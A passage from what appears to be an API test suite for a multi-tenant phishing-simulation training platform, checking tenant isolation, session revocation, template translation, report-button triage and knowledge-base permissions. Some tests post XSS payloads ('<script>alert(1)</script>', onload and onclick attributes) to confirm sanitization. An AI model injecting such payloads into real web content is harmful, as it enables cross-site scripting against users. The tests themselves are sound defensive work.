  const { status: newCampaignBlockedStatus } = await api('/campaigns', { method: 'POST', body: JSON.stringify({ name: 'should fail', objective: 'REDUCE_CLICKS', scenarioId: templateId, employeeIds: [employee.id] }) }, orgA.accessToken);
  assert(newCampaignBlockedStatus === 400, 'a new campaign cannot be created against an UNPUBLISHED template');
  const { status: existingReportStillWorks } = await api(`/campaigns/${campaign.id}/report`, {}, orgA.accessToken);
  assert(existingReportStillWorks === 200, "the pre-existing campaign's report keeps working after the template is unpublished");

  // --- deletion is refused while a campaign references it; archiving is the correct alternative ---
  const { status: deleteBlockedStatus } = await api(`/admin/scenarios/${templateId}`, { method: 'DELETE' }, platformAdmin.accessToken);
  assert(deleteBlockedStatus === 403, 'a template used by a campaign cannot be physically deleted');
  const { status: archiveStatus, body: archivedTemplate } = await api(`/admin/scenarios/${templateId}/archive`, { method: 'POST' }, platformAdmin.accessToken);
  assert((archiveStatus === 200 || archiveStatus === 201) && archivedTemplate.status === 'ARCHIVED', 'archiving succeeds instead, preserving history');

  // --- tenant custom scenarios: sanitized, immediately usable, and strictly isolated per organization ---
  const { body: customScenario } = await api(
    '/scenarios',
    { method: 'POST', body: JSON.stringify({ name: `Org A custom ${stamp}`, category: 'IT', subject: 'x', senderName: 'IT', senderEmail: 'it@example.com', bodyHtml: '<script>alert(1)</script><p onload="x()">hi</p>' }) },
    orgA.accessToken,
  );
  assert(customScenario.status === 'PUBLISHED' && !customScenario.bodyHtml.includes('<script') && !customScenario.bodyHtml.includes('onload'), "a tenant's own scenario is immediately usable and still server-side sanitized");
  const { status: crossOrgReadStatus } = await api(`/scenarios/${customScenario.id}`, {}, orgB.accessToken);
  assert(crossOrgReadStatus === 404, "org B cannot read org A's custom scenario (404, not the record)");
  const { status: crossOrgWriteStatus } = await api(`/scenarios/${customScenario.id}`, { method: 'PATCH', body: JSON.stringify({ name: 'hacked' }) }, orgB.accessToken);
  assert(crossOrgWriteStatus === 404, "org B cannot modify org A's custom scenario");

  // --- duplicate: an independent, editable copy that never touches the original ---
  const { body: dupSource } = await api(
    '/admin/scenarios',
    { method: 'POST', body: JSON.stringify({ name: `Dup source ${stamp}`, category: 'FINANCE', subject: 'Original subject', senderName: 'Finance', senderEmail: 'finance@example.com', bodyHtml: '<p>Original</p>' }) },
    platformAdmin.accessToken,
  );
  await api(`/admin/scenarios/${dupSource.id}/publish`, { method: 'POST' }, platformAdmin.accessToken);
  const { status: dupStatus, body: duplicated } = await api(`/scenarios/${dupSource.id}/duplicate`, { method: 'POST' }, orgB.accessToken);
  assert((dupStatus === 200 || dupStatus === 201) && duplicated.source === 'CUSTOM' && duplicated.organizationId, 'duplicating a global template creates an independent organization-owned CUSTOM copy');
  const { body: dupEdited } = await api(`/scenarios/${duplicated.id}`, { method: 'PATCH', body: JSON.stringify({ subject: 'Edited copy only' }) }, orgB.accessToken);
  assert(dupEdited.subject === 'Edited copy only', "editing the duplicate succeeds and doesn't require touching the global original");
  const { body: originalUnaffected } = await api(`/admin/scenarios/${dupSource.id}`, {}, platformAdmin.accessToken);
  assert(originalUnaffected.subject === 'Original subject', 'the original global template is completely unaffected by edits to a client duplicate');

  // Publishing through /admin/scenarios now makes a template reachable in every tenant's
  // /campaigns/library (see the library-catalogue block below) — archive this disposable test
  // fixture so repeated smoke runs never accumulate junk there.
  await api(`/admin/scenarios/${dupSource.id}/archive`, { method: 'POST' }, platformAdmin.accessToken);
}

async function testTemplateLanguageAndUsage(orgA, orgB) {
  console.log('\nTemplate language field, manual translate-by-duplication, and usageCount signal');
  const stamp = Date.now();
  const platformAdmin = await adminLogin();

  // --- page templates: default language, translate creates a linked FR-independent copy ---
  const { status: createStatus, body: pageTemplate } = await api(
    '/page-templates',
    { method: 'POST', body: JSON.stringify({ name: `Lang PT ${stamp}`, description: 'x', category: 'IT', contentType: 'HTML', body: '<p>Bonjour {{first_name}}</p>' }) },
    orgA.accessToken,
  );
  assert(createStatus === 201 || createStatus === 200, 'page template created');
  assert(pageTemplate.language === 'fr', 'a page template defaults to language "fr" when none is given');

  const { status: explicitLangStatus, body: enPageTemplate } = await api(
    '/page-templates',
    { method: 'POST', body: JSON.stringify({ name: `Lang PT EN ${stamp}`, description: 'x', category: 'IT', contentType: 'HTML', body: '<p>Hi</p>', language: 'en' }) },
    orgA.accessToken,
  );
  assert((explicitLangStatus === 201 || explicitLangStatus === 200) && enPageTemplate.language === 'en', 'a page template can be created with an explicit language');

  const { status: badLangStatus } = await api(
    '/page-templates',
    { method: 'POST', body: JSON.stringify({ name: `Bad lang ${stamp}`, description: 'x', category: 'IT', contentType: 'HTML', body: '<p>x</p>', language: 'zz' }) },
    orgA.accessToken,
  );
  assert(badLangStatus === 400, 'an unsupported language code is rejected (not silently accepted)');

  const { status: translateStatus, body: translated } = await api(`/page-templates/${pageTemplate.id}/translate`, { method: 'POST', body: JSON.stringify({ language: 'es' }) }, orgA.accessToken);
  assert((translateStatus === 201 || translateStatus === 200) && translated.id !== pageTemplate.id, 'translate creates a new, independent template row');
  assert(translated.language === 'es', 'the translated copy is tagged with the target language');
  assert(translated.body === pageTemplate.body, 'the translated copy starts as a verbatim content copy — no automatic translation is performed');
  assert(translated.translationOfId === pageTemplate.id, 'the translated copy links back to its source via translationOfId');

  const { body: refetchedSource } = await api(`/page-templates/${pageTemplate.id}`, {}, orgA.accessToken);
  assert(refetchedSource.language === 'fr' && refetchedSource.body === pageTemplate.body, "translating a template never mutates the source template's own language or content");

  const { status: crossOrgTranslateStatus } = await api(`/page-templates/${pageTemplate.id}/translate`, { method: 'POST', body: JSON.stringify({ language: 'de' }) }, orgB.accessToken);
  assert(crossOrgTranslateStatus === 404, "org B cannot translate org A's private page template");

  // --- email templates: same translate contract ---
  const { body: emailTemplate } = await api(
    '/email-templates',
    { method: 'POST', body: JSON.stringify({ name: `Lang ET ${stamp}`, subject: 'Sujet', category: 'Général', contentType: 'HTML', body: '<p>Bonjour</p>' }) },
    orgA.accessToken,
  );
  assert(emailTemplate.language === 'fr', 'an email template defaults to language "fr" when none is given');
  const { status: emailTranslateStatus, body: translatedEmail } = await api(`/email-templates/${emailTemplate.id}/translate`, { method: 'POST', body: JSON.stringify({ language: 'it' }) }, orgA.accessToken);
  assert((emailTranslateStatus === 201 || emailTranslateStatus === 200) && translatedEmail.language === 'it' && translatedEmail.translationOfId === emailTemplate.id, 'email template translate mirrors the page-template contract');

  // --- platform-admin translate on the global library ---
  const { body: globalPageTemplate } = await api('/admin/page-templates', { method: 'POST', body: JSON.stringify({ name: `Global PT ${stamp}`, description: 'x', category: 'IT', contentType: 'HTML', body: '<p>Global</p>' }) }, platformAdmin.accessToken);
  createdGlobalPageTemplates.push(globalPageTemplate.id);
  const { status: adminTranslateStatus, body: adminTranslated } = await api(`/admin/page-templates/${globalPageTemplate.id}/translate`, { method: 'POST', body: JSON.stringify({ language: 'nl' }) }, platformAdmin.accessToken);
  if (adminTranslated?.id) createdGlobalPageTemplates.push(adminTranslated.id);
  assert((adminTranslateStatus === 201 || adminTranslateStatus === 200) && adminTranslated.organizationId === null && adminTranslated.language === 'nl', 'platform admin can translate a global system template, keeping the copy global (organizationId null)');
  const { status: tenantAdminTranslateBlocked } = await api(`/admin/page-templates/${globalPageTemplate.id}/translate`, { method: 'POST', body: JSON.stringify({ language: 'pt' }) }, orgA.accessToken);
  assert(tenantAdminTranslateBlocked === 403, 'a regular tenant cannot translate a global system template via the admin route');

  // --- usageCount: reflects real campaign usage, visible on both list() and adminList() ---
  const { body: listBeforeUse } = await api('/page-templates', {}, orgA.accessToken);
  const beforeUse = listBeforeUse.find((t) => t.id === pageTemplate.id);
  assert(beforeUse && beforeUse.usageCount === 0, 'a never-used page template reports usageCount 0 in the library listing');

  const { body: employees } = await api('/employees', {}, orgA.accessToken);
  const employee = employees.data[0];
  const { body: usageCampaign } = await api(
    '/campaigns',
    { method: 'POST', body: JSON.stringify({ name: `Usage count ${stamp}`, objective: 'REDUCE_CLICKS', emailTemplateId: emailTemplate.id, landingPageTemplateId: pageTemplate.id, employeeIds: [employee.id] }) },
    orgA.accessToken,
  );
  assert(usageCampaign.landingPageTemplateId === pageTemplate.id, 'the campaign used to test usageCount really references the page template');

  const { body: listAfterUse } = await api('/page-templates', {}, orgA.accessToken);
  const afterUse = listAfterUse.find((t) => t.id === pageTemplate.id);
  assert(afterUse && afterUse.usageCount === 1, `usageCount increments once a campaign references the template (got ${afterUse?.usageCount})`);

  const { body: adminList } = await api('/admin/page-templates', {}, platformAdmin.accessToken);
  const adminGlobalRow = adminList.find((t) => t.id === globalPageTemplate.id);
  assert(adminGlobalRow && adminGlobalRow.usageCount === 0, 'the platform-admin catalog listing also exposes usageCount per template');
}

async function testMultiTenantSecurityMatrix(orgA, orgB) {
  console.log('\nMulti-tenant security matrix (IDOR / BOLA / stale-session / cache isolation)');
  const stamp = Date.now();

  // --- (1) GET a resource across tenants must 404, not the record and not 403 ---
  const { body: employee } = await api(
    '/employees',
    { method: 'POST', body: JSON.stringify({ email: `mtx-emp-${stamp}@example.com`, firstName: 'Mtx', lastName: 'Employee' }) },
    orgA.accessToken,
  );
  const { body: catalog } = await api('/scenarios', {}, orgA.accessToken);
  const scenarioId = catalog[0]?.id;
  const { body: campaign } = await api(
    '/campaigns',
    { method: 'POST', body: JSON.stringify({ name: `Matrix campaign ${stamp}`, objective: 'RAISE_AWARENESS', scenarioId, employeeIds: [employee.id] }) },
    orgA.accessToken,
  );
  assert(campaign.id, `org A can create a campaign to use as the cross-tenant target (${JSON.stringify(campaign)})`);

  assert((await api(`/campaigns/${campaign.id}`, {}, orgB.accessToken)).status === 404, "(1) org B requesting org A's campaign by ID is denied (404)");

  // --- (4) modifying a cross-tenant resource must also 404 (not just reads) ---
  assert((await api(`/campaigns/${campaign.id}/cancel`, { method: 'POST' }, orgB.accessToken)).status === 404, "(4) org B cannot cancel (modify) org A's campaign");
  assert((await api(`/employees/${employee.id}`, { method: 'PATCH', body: JSON.stringify({ firstName: 'Hijacked' }) }, orgB.accessToken)).status === 404, "org B cannot modify org A's employee");

  // --- (6) creating a campaign against another org's employee must never silently cross-assign it ---
  const { body: catalogB } = await api('/scenarios', {}, orgB.accessToken);
  const { status: crossRecipientStatus, body: crossRecipientBody } = await api(
    '/campaigns',
    { method: 'POST', body: JSON.stringify({ name: 'Cross-tenant recipient attempt', objective: 'RAISE_AWARENESS', scenarioId: catalogB[0]?.id, employeeIds: [employee.id] }) },
    orgB.accessToken,
  );
  assert(crossRecipientStatus === 400 && crossRecipientBody?.code === 'NO_RECIPIENTS', "(6) org B creating a campaign that only names org A's employee resolves zero recipients and is rejected, never silently cross-assigned");

  // --- (7) launching a campaign the caller doesn't own must 404, exercising the same tenant check
  // the worker's job producers rely on (CampaignsService.launch() -> findOrThrow) ---
  assert((await api(`/campaigns/${campaign.id}/launch`, { method: 'POST' }, orgB.accessToken)).status === 404, "(7) org B cannot launch org A's campaign — the same ownership check that keeps the delivery worker from ever building a cross-tenant job");

  // --- (8) cache isolation: org B's dashboard must never surface org A's cached campaign data ---
  const { body: orgADashboard } = await api('/dashboard?period=30d', {}, orgA.accessToken);
  // The campaign just created is a draft: "À faire" counts it, the recent campaigns (scheduled or sent only) do not list it.
  // Isolation is checked on org A's campaigns that ARE listed: org B's cached dashboard must contain none of them.
  const orgACampaignIds = (orgADashboard.recentCampaigns ?? []).map((c) => c.id);
  assert(orgACampaignIds.length > 0, "org A's own dashboard (populating the dashboard:{orgA}:30d cache entry) lists its sent campaigns");
  assert(campaign.status !== 'DRAFT' || !orgACampaignIds.includes(campaign.id), 'a draft is never listed among the recent campaigns (it has no result; "À faire" counts it)');
  const { body: orgBDashboard } = await api('/dashboard?period=30d', {}, orgB.accessToken);
  assert(![campaign.id, ...orgACampaignIds].some((id) => JSON.stringify(orgBDashboard).includes(id)), "(8) org B's dashboard (a separate dashboard:{orgB}:30d cache entry) never contains any of org A's campaigns, anywhere");

  // --- (10) platform admin routes are denied to a tenant OWNER, even the platform admin's own org's OWNER ---
  assert((await api('/admin/scenarios', {}, orgA.accessToken)).status === 403, "(10) a tenant OWNER cannot reach a platform-admin-only route");

  // --- deactivation of a still-logged-in user must take effect on their NEXT request, not just on
  // their next login — regression test for the RolesGuard (JWT-trusting, no DB re-check) gap that
  // used to leave groups/training/employees reachable for up to 7 days after deactivation. ---
  const { body: staffer } = await createMember({ firstName: 'Stale', lastName: 'Session', email: `mtx-staff-${stamp}@example.com`, password: 'Password123!', role: 'ADMIN' }, orgA.accessToken);
  const stafferSession = await login(`mtx-staff-${stamp}@example.com`, 'Password123!');
  assert((await api('/groups', {}, stafferSession.accessToken)).status === 200, "a freshly-created ADMIN's token works on /groups before deactivation");
  assert((await api('/training', {}, stafferSession.accessToken)).status === 200, "...and on /training");
  assert((await api('/employees', {}, stafferSession.accessToken)).status === 200, "...and on /employees");

  await api(`/users/${staffer.id}`, { method: 'DELETE' }, orgA.accessToken); // removes the membership, does not delete the account

  const [groupsAfter, trainingAfter, employeesAfter] = await Promise.all([
    api('/groups', {}, stafferSession.accessToken),
    api('/training', {}, stafferSession.accessToken),
    api('/employees', {}, stafferSession.accessToken),
  ]);
  assert(groupsAfter.status === 403, `the SAME still-unexpired JWT is denied on /groups immediately after deactivation, no re-login needed (got ${groupsAfter.status})`);
  assert(trainingAfter.status === 403, `...and on /training (got ${trainingAfter.status})`);
  assert(employeesAfter.status === 403, `...and on /employees (got ${employeesAfter.status})`);
}

async function testMultiOrganizationReseller(orgA, orgB) {
  console.log('\nMulti-organization (reseller) accounts: entitlement, creation, switching, isolation');
  const stamp = Date.now();
  const platformAdmin = await adminLogin();

  // --- creating an organization requires the platform-granted entitlement, checked fresh ---
  const { status: deniedStatus } = await api('/organizations', { method: 'POST', body: JSON.stringify({ name: `Should be rejected ${stamp}` }) }, orgA.accessToken);
  assert(deniedStatus === 403, 'a regular (non-reseller) OWNER cannot create an additional organization');

  // --- AdminUsersController is platform-admin-only, like every other /admin/* surface ---
  const { status: adminBlockedStatus } = await api(`/admin/users?email=${encodeURIComponent(orgA.user.email)}`, {}, orgA.accessToken);
  assert(adminBlockedStatus === 403, 'a tenant OWNER cannot reach the platform admin user-lookup route');

  // --- clara@humely.io is seeded with canCreateOrganizations: true — creates a second organization ---
  const { status: createOrgStatus, body: newOrg } = await api('/organizations', { method: 'POST', body: JSON.stringify({ name: `Reseller Client ${stamp}` }) }, platformAdmin.accessToken);
  assert((createOrgStatus === 200 || createOrgStatus === 201) && newOrg.id, `a canCreateOrganizations account can create an additional organization (${JSON.stringify(newOrg)})`);

  const { body: mine } = await api('/organizations/mine', {}, platformAdmin.accessToken);
  assert(mine.some((o) => o.id === newOrg.id && o.role === 'OWNER'), 'the new organization appears in /organizations/mine with OWNER role');
  assert(mine.length >= 2, 'the reseller account now belongs to at least two organizations (its original home org + the new one)');

  // --- switching requires a real, active membership — a client-supplied organizationId alone proves nothing ---
  const { status: switchDeniedStatus } = await api('/auth/switch-organization', { method: 'POST', body: JSON.stringify({ organizationId: orgA.user.tenantId }) }, platformAdmin.accessToken);
  assert(switchDeniedStatus === 404, "the reseller cannot switch into org A's organization — no membership there");
  const { status: crossSwitchStatus } = await api('/auth/switch-organization', { method: 'POST', body: JSON.stringify({ organizationId: newOrg.id }) }, orgA.accessToken);
  assert(crossSwitchStatus === 404, "org A's own account cannot switch into the reseller's new organization either");

  // --- switching into an organization the account IS a member of re-issues a session scoped there ---
  const { status: switchStatus, body: switched } = await api('/auth/switch-organization', { method: 'POST', body: JSON.stringify({ organizationId: newOrg.id }) }, platformAdmin.accessToken);
  assert((switchStatus === 200 || switchStatus === 201) && switched.user.tenantId === newOrg.id && switched.user.role === 'OWNER', `switching into the new organization returns a session scoped to it, with the OWNER role held there (got ${switchStatus})`);

  const { status: newOrgCampaignsStatus } = await api('/campaigns', {}, switched.accessToken);
  assert(newOrgCampaignsStatus === 200, 'the switched session actually works — can read campaigns in the new organization');
  const { body: usersInNewOrg } = await api('/users', {}, switched.accessToken);
  assert(usersInNewOrg.some((u) => u.email === platformAdmin.user.email), 'the reseller correctly appears in the member list of the organization it just created (not only its original home org)');

  // --- the entitlement itself is platform-controlled: grant, use, revoke, denied again ---
  const { status: grantStatus, body: granted } = await api(`/admin/users/${orgA.user.id}/multi-tenant-access`, { method: 'PATCH', body: JSON.stringify({ canCreateOrganizations: true }) }, platformAdmin.accessToken);
  assert(grantStatus === 200 && granted.canCreateOrganizations === true, 'a platform admin can grant the multi-tenant entitlement to any account');

  // The JWT org A already holds doesn't carry canCreateOrganizations (checked fresh, not trusted
  // from the token) — so the SAME still-valid token starts succeeding immediately, no re-login.
  const { status: nowAllowedStatus, body: orgAOrg2 } = await api('/organizations', { method: 'POST', body: JSON.stringify({ name: `Org A client ${stamp}` }) }, orgA.accessToken);
  assert(nowAllowedStatus === 200 || nowAllowedStatus === 201, `after being granted the entitlement, the SAME token can now create an organization (got ${nowAllowedStatus}: ${JSON.stringify(orgAOrg2)})`);

  const { status: revokeStatus, body: revoked } = await api(`/admin/users/${orgA.user.id}/multi-tenant-access`, { method: 'PATCH', body: JSON.stringify({ canCreateOrganizations: false }) }, platformAdmin.accessToken);
  assert(revokeStatus === 200 && revoked.canCreateOrganizations === false, 'a platform admin can revoke the entitlement again');
  const { status: deniedAgainStatus } = await api('/organizations', { method: 'POST', body: JSON.stringify({ name: `Should be rejected again ${stamp}` }) }, orgA.accessToken);
  assert(deniedAgainStatus === 403, 'the SAME still-valid token is denied again immediately after revocation, no re-login needed');

  // --- a single-org account is entirely unaffected: it belongs to exactly one organization ---
  const { body: orgBMine } = await api('/organizations/mine', {}, orgB.accessToken);
  assert(orgBMine.length === 1 && orgBMine[0].id === orgB.user.tenantId, "a regular single-org account's /organizations/mine still returns exactly its one organization");
}

async function testReportButton(orgA, orgB) {
  console.log('\nReport button (Outlook/Gmail): simulation correlation, real-report triage, isolation');
  const stamp = Date.now();

  // Uses orgB, not orgA: by this point in the suite orgA's SMTP has been deliberately broken
  // (testSmtpConnectionAndTestEmailErrors), so a campaign launched from orgA would genuinely fail
  // to send and never reach the "sent" cohort the funnel's reported-count is scoped to — same
  // reason testTrackingFunnelAndAnalytics runs before those SMTP tests instead of switching orgs.
  const { body: employee } = await api('/employees', { method: 'POST', body: JSON.stringify({ email: `reportbtn-${stamp}@example.com`, firstName: 'Report', lastName: 'Btn' }) }, orgB.accessToken);
  const { body: scenarios } = await api('/scenarios', {}, orgB.accessToken);
  const { body: campaign } = await api(
    '/campaigns',
    { method: 'POST', body: JSON.stringify({ name: `Report button ${stamp}`, objective: 'RAISE_AWARENESS', scenarioId: scenarios[0]?.id, employeeIds: [employee.id] }) },
    orgB.accessToken,
  );
  const { status: launchStatus, body: launch } = await api(`/campaigns/${campaign.id}/launch`, { method: 'POST' }, orgB.accessToken);
  assert((launchStatus === 200 || launchStatus === 201) && launch._devTrackingUrls?.length === 1, `report-button test campaign launches (${launchStatus})`);
  const token = launch._devTrackingUrls[0].trackingUrl.split('/t/')[1];

  // --- the add-in's public endpoint needs no auth of its own — the token IS the credential ---
  const { status: simStatus, body: simResult } = await api(
    '/report-button/report',
    { method: 'POST', body: JSON.stringify({ reporterEmail: employee.email, reportToken: token, subject: 'Facture en attente', source: 'OUTLOOK' }) },
  );
  assert(simStatus === 200 && simResult.isSimulation === true, `a token from a real simulation correlates and is reported as such (${JSON.stringify(simResult)})`);

  // Delivery is async (BullMQ) — poll briefly for the SENT event, same as testTrackingFunnelAndAnalytics,
  // before trusting the funnel's reported-count (which is scoped to the "sent" cohort).
  let reportedConfirmed = false;
  for (let attempt = 0; attempt < 10; attempt += 1) {
    const { body: pending } = await api(`/campaigns/${campaign.id}/report`, {}, orgB.accessToken);
    if (pending.funnel.find((f) => f.key === 'reported')?.unique === 1) { reportedConfirmed = true; break; }
    await new Promise((resolve) => setTimeout(resolve, 500));
  }
  assert(reportedConfirmed, "the underlying campaign recipient is actually marked REPORTED — reuses TrackingService.reportSuspicious, doesn't just fake a response");

  // --- an unrecognized token (or none) never errors — it's treated as a real, external report ---
  const { status: realStatus, body: realResult } = await api(
    '/report-button/report',
    { method: 'POST', body: JSON.stringify({ reportKey: await reportKeyOf(orgB.accessToken), reporterEmail: employee.email, reportToken: 'not-a-real-token-at-all', subject: 'Urgent: verify your account', senderEmail: 'attacker@evil.example', source: 'GMAIL' }) },
  );
  assert(realStatus === 200 && realResult.isSimulation === false, `an unrecognized token is treated as a genuine report, not an error (${JSON.stringify(realResult)})`);

  const { status: unknownReporterStatus, body: unknownReporterResult } = await api(
    '/report-button/report',
    { method: 'POST', body: JSON.stringify({ reportKey: await reportKeyOf(orgB.accessToken), reporterEmail: `nobody-${stamp}@nowhere.example`, subject: `Random spam ${stamp}` }) },
  );
  assert(unknownReporterStatus === 200 && unknownReporterResult.isSimulation === false, 'a reporter email matching no known employee still succeeds gracefully');
  assert((await api('/report-button/reports', {}, orgB.accessToken)).body.some((r) => r.subject === `Random spam ${stamp}` && r.employeeMatched === false), 'with the organisation key, a report from an address it does not know is filed for that organisation, attributed to nobody');

  // --- without the organisation's key, a real report is not filed: an address alone never says whose it is (anybody can type one) ---
  const forged = await api('/report-button/report', { method: 'POST', body: JSON.stringify({ reporterEmail: employee.email, subject: `Forged ${stamp}`, senderEmail: 'attacker@evil.example', source: 'OUTLOOK' }) });
  assert(forged.status === 200 && forged.body.isSimulation === false && /mis à jour/.test(forged.body.message), `a report without the key is answered (the add-in must be updated) but not filed (${forged.body?.message})`);
  const badKey = await api('/report-button/report', { method: 'POST', body: JSON.stringify({ reportKey: 'x'.repeat(43), reporterEmail: employee.email, subject: `Forged ${stamp}`, source: 'OUTLOOK' }) });
  assert(badKey.status === 200 && /mis à jour/.test(badKey.body.message), 'a made-up key is the same as none');
  assert(!(await api('/report-button/reports', {}, orgB.accessToken)).body.some((r) => r.subject === `Forged ${stamp}`), 'neither forged report reached the organisation of the employee whose address was used');
  // A rotated key replaces the old one at once.
  const oldKey = await reportKeyOf(orgB.accessToken);
  const rotated = await api('/report-button/installation/rotate', { method: 'POST' }, orgB.accessToken);
  assert(rotated.status === 201 && rotated.body.reportKey !== oldKey && rotated.body.manifestUrl.includes(encodeURIComponent(rotated.body.reportKey)), 'the key can be replaced, and the manifest URL carries the new one');
  const withOld = await api('/report-button/report', { method: 'POST', body: JSON.stringify({ reportKey: oldKey, reporterEmail: employee.email, subject: `Old key ${stamp}`, source: 'OUTLOOK' }) });
  assert(/mis à jour/.test(withOld.body.message) && !(await api('/report-button/reports', {}, orgB.accessToken)).body.some((r) => r.subject === `Old key ${stamp}`), 'the replaced key no longer files anything');
  assert((await api('/report-button/installation', {}, orgA.accessToken)).body.reportKey !== rotated.body.reportKey, 'each organisation has its own key');

  // --- tenant isolation on the triage list --- (the real report resolved against orgB's employee)
  const { body: orgBReports } = await api('/report-button/reports', {}, orgB.accessToken);
  assert(orgBReports.some((r) => r.senderEmail === 'attacker@evil.example'), "org B sees the real report filed against its own employee's email");
  const { body: orgAReports } = await api('/report-button/reports', {}, orgA.accessToken);
  assert(!orgAReports.some((r) => r.senderEmail === 'attacker@evil.example'), "org A's report list never contains org B's real report");

  const { status: unauthStatus } = await api('/report-button/reports', {});
  assert(unauthStatus === 401, 'the triage list itself still requires authentication, unlike the public report-submission endpoint');
}

async function testKnowledgeBase(orgA, orgB) {
  console.log('\nKnowledge base: two audiences, global vs org content, permissions, public access by org slug');
  const stamp = Date.now();
  const platformAdmin = await adminLogin();

  // --- tenant CRUD (EMPLOYEE audience only) + isolation ---
  const { status: createStatus, body: article } = await api(
    '/knowledge-base',
    { method: 'POST', body: JSON.stringify({ title: `Org A policy ${stamp}`, category: 'Politique interne', body: '<p onclick="x()">Signalez <script>alert(1)</script>tout email suspect.</p>' }) },
    orgA.accessToken,
  );
  assert(createStatus === 201 || createStatus === 200, 'org A can create its own EMPLOYEE-audience article');
  assert(article.organizationId, "the created article is tied to org A, not global");
  assert(!article.body.includes('<script') && !article.body.includes('onclick'), 'article body is sanitized server-side just like page/email templates');

  const { status: crossReadStatus } = await api(`/knowledge-base/${article.id}`, {}, orgB.accessToken);
  assert(crossReadStatus === 404, "org B cannot read org A's private article");
  const { status: crossUpdateStatus } = await api(`/knowledge-base/${article.id}`, { method: 'PATCH', body: JSON.stringify({ title: 'hijacked', body: '<p>x</p>' }) }, orgB.accessToken);
  assert(crossUpdateStatus === 404, "org B cannot modify org A's private article");
  const { body: orgBList } = await api('/knowledge-base', {}, orgB.accessToken);
  assert(!orgBList.some((a) => a.id === article.id), "org A's private article never appears in org B's listing");

  // --- the tenant DTO has no audience field at all: forbidNonWhitelisted rejects the attempt
  // outright (400) rather than silently downgrading or accepting it ---
  const { status: attemptedAdminStatus } = await api(
    '/knowledge-base',
    { method: 'POST', body: JSON.stringify({ title: `Sneaky ${stamp}`, body: '<p>x</p>', audience: 'ADMIN' }) },
    orgA.accessToken,
  );
  assert(attemptedAdminStatus === 400, 'a tenant can never create an ADMIN-audience (help center) article — the unknown field is rejected outright, not silently downgraded');
  assert(article.audience === 'EMPLOYEE', 'every article a tenant creates through the normal route is EMPLOYEE-audience');

  // --- knowledge_base.manage is required to write; knowledge_base.view alone is not enough ---
  const { body: viewerUser } = await createMember({ firstName: 'KB', lastName: 'Viewer', email: `kb-viewer-${stamp}@example.com`, password: 'Password123!', role: 'ANALYST', permissionRevokes: [] }, orgA.accessToken);
  void viewerUser;
  const viewerSession = await login(`kb-viewer-${stamp}@example.com`, 'Password123!');
  assert((await api('/knowledge-base', {}, viewerSession.accessToken)).status === 200, 'ANALYST has knowledge_base.view by default and can read the org library');
  const { status: viewerCreateStatus } = await api('/knowledge-base', { method: 'POST', body: JSON.stringify({ title: 'Blocked', body: '<p>x</p>' }) }, viewerSession.accessToken);
  assert(viewerCreateStatus === 403, 'ANALYST lacks knowledge_base.manage by default and cannot create an article');

  // --- global content (Humely-authored via the platform-admin surface) is visible to every tenant ---
  const { body: globalEmployeeArticle } = await api(
    '/admin/knowledge-base',
    { method: 'POST', body: JSON.stringify({ audience: 'EMPLOYEE', title: `Global tip ${stamp}`, category: 'Bases', body: '<p>Vérifiez toujours l’expéditeur.</p>' }) },
    platformAdmin.accessToken,
  );
  const { body: globalHelpArticle } = await api(
    '/admin/knowledge-base',
    { method: 'POST', body: JSON.stringify({ audience: 'ADMIN', title: `Global help ${stamp}`, category: 'Prise en main', body: '<p>Créez votre première campagne.</p>' }) },
    platformAdmin.accessToken,
  );
  for (const article of [globalEmployeeArticle, globalHelpArticle]) if (article?.id) createdGlobalArticles.push(article.id);
  assert(globalEmployeeArticle.organizationId === null && globalHelpArticle.organizationId === null, 'platform-admin-authored articles are global (organizationId null)');

  const { status: tenantAdminBlockedStatus } = await api('/admin/knowledge-base', {}, orgA.accessToken);
  assert(tenantAdminBlockedStatus === 403, 'a tenant OWNER cannot reach the platform-admin knowledge-base surface');

  const { body: orgAList } = await api('/knowledge-base', {}, orgA.accessToken);
  assert(orgAList.some((a) => a.id === globalEmployeeArticle.id), "org A's employee library includes the global Humely article");
  assert(!orgAList.some((a) => a.id === globalHelpArticle.id), 'the global ADMIN-audience (help center) article never leaks into the employee library');

  // --- help center: read-only, ADMIN-audience only, no dedicated permission required ---
  const { body: helpList } = await api('/help-center', {}, orgA.accessToken);
  assert(helpList.some((a) => a.id === globalHelpArticle.id), 'the help center lists the global ADMIN-audience article');
  assert(!helpList.some((a) => a.id === globalEmployeeArticle.id), 'the help center never lists EMPLOYEE-audience articles');

  const { body: noKbUser } = await createMember({ firstName: 'No', lastName: 'KB', email: `kb-none-${stamp}@example.com`, password: 'Password123!', role: 'ANALYST', permissionRevokes: ['knowledge_base.view'] }, orgA.accessToken);
  void noKbUser;
  const noKbSession = await login(`kb-none-${stamp}@example.com`, 'Password123!');
  assert((await api('/knowledge-base', {}, noKbSession.accessToken)).status === 403, 'without knowledge_base.view, the tenant employee-library route is denied');
  assert((await api('/help-center', {}, noKbSession.accessToken)).status === 200, 'the help center has no permission gate at all — reachable even with knowledge_base.view explicitly revoked');

  // --- duplicating a global article creates an independent, editable org-owned copy ---
  const { status: dupStatus, body: duplicated } = await api(`/knowledge-base/${globalEmployeeArticle.id}/duplicate`, { method: 'POST' }, orgB.accessToken);
  assert((dupStatus === 200 || dupStatus === 201) && duplicated.organizationId, 'duplicating a global article creates an org-owned copy');
  const { body: dupEdited } = await api(`/knowledge-base/${duplicated.id}`, { method: 'PATCH', body: JSON.stringify({ title: 'Edited copy', body: '<p>Edited</p>' }) }, orgB.accessToken);
  assert(dupEdited.title === 'Edited copy', 'editing the duplicate succeeds without touching the global original');
  const { body: originalUnaffected } = await api(`/knowledge-base/${globalEmployeeArticle.id}`, {}, orgA.accessToken);
  assert(originalUnaffected.title === `Global tip ${stamp}`, 'the original global article is unaffected by edits to a client duplicate');

  // --- public, unauthenticated surface: resolved by org slug, EMPLOYEE audience only ---
  const { body: orgAProfile } = await api('/organizations/me', {}, orgA.accessToken);
  const { body: orgBProfile } = await api('/organizations/me', {}, orgB.accessToken);

  const { status: publicListStatus, body: publicList } = await api(`/public/knowledge-base?org=${orgAProfile.slug}`);
  assert(publicListStatus === 200, 'the public knowledge base is reachable without authentication');
  assert(publicList.some((a) => a.id === article.id), "org A's own article appears in its public library");
  assert(publicList.some((a) => a.id === globalEmployeeArticle.id), 'the global Humely article also appears in every org’s public library');
  assert(!publicList.some((a) => a.id === globalHelpArticle.id), 'the ADMIN-audience help-center article never appears in the public employee library');

  const { body: publicListOrgB } = await api(`/public/knowledge-base?org=${orgBProfile.slug}`);
  assert(!publicListOrgB.some((a) => a.id === article.id), "org A's private article never appears in org B's public library");

